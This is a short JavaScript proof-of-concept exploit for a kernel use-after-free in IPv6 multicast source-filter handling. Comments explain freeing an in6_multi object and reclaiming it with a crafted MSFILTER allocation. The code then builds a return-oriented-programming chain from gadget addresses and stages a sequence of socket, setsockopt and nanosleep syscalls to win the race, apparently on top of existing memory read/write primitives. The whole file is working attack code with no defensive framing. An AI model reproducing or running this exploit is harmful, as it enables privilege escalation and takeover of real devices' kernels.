// First reclaim attempt.
// A: join ff02::dead; thread loops MSFILTER(nsrcs=1).
// main: leave A -> frees 152-byte in6_multi (256 bucket).
// B: join ff02::beef; MSFILTER(nsrcs=2) => kss malloc(256) from user list,
//    which may reclaim the freed in6_multi. Padding shapes a benign fake:
//    refcount high, empty source tree, zero counters.
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};

  const rqA=m(20);w(rqA,0x2ff);w(rqA+12,0xadde0000);w(rqA+16,1);          // ff02::dead
  const rqB=m(20);w(rqB,0x2ff);w(rqB+12,0xbeef0000);w(rqB+16,1);          // ff02::beef

  const mfA=m(0x118);w(mfA,1);w(mfA+4,1);w(mfA+8,1);w(mfA+0x10,0x1c1c);w(mfA+0x18,0x2ff);w(mfA+0x24,0xadde0000);
  const scA=mfA+0x98;w(mfA+0x90,scA);w(scA,0x1c1c);w(scA+8,0xb80d0120);w(scA+0x14,0x01000000);

  const mfB=m(0x198);w(mfB,1);w(mfB+4,1);w(mfB+8,2);w(mfB+0x10,0x1c1c);w(mfB+0x18,0x2ff);w(mfB+0x24,0xbeef0000);
  const scB=mfB+0x98;w(mfB+0x90,scB);                                    // 256-byte source list
  w(scB,0x1c1c);                                                        // entry0 len/family (addr ::)
  w(scB+128,0x1c1c);                                                    // entry1 len/family (addr ::)
  w(scB+48,0x1000);                                                     // in6m_refcount (fake) = 0x1000

  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x40),ts=m(0x10);
  w(ts,0);w(ts+8,50000000);
  const H=st+0x400;let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
  pr(t.pop_rax,0x69);pr(t.pop_rdi,5);pr(t.pop_rsi,41);pr(t.pop_rdx,74);pr(t.pop_rcx,mfA);pr(t.pop_r8,0x98);pr(t.pop_r9,0);
  e(t.syscall_wrapper);e(t.pop_rsp);e(H);
  const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);

  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8},{tag:'rqB',addr:rqB,length:20}];
  return [
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'skA'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,12,rqA,20,0],tag:'joinA'},
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'skB'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[6,41,12,rqB,20,0],tag:'joinB'},
    {address:b+0x1d470,args:[p,0x68],tag:'thr'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,13,rqA,20,0],tag:'leaveA'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[6,41,74,mfB,0x198],tag:'reclaimB'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'sp'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
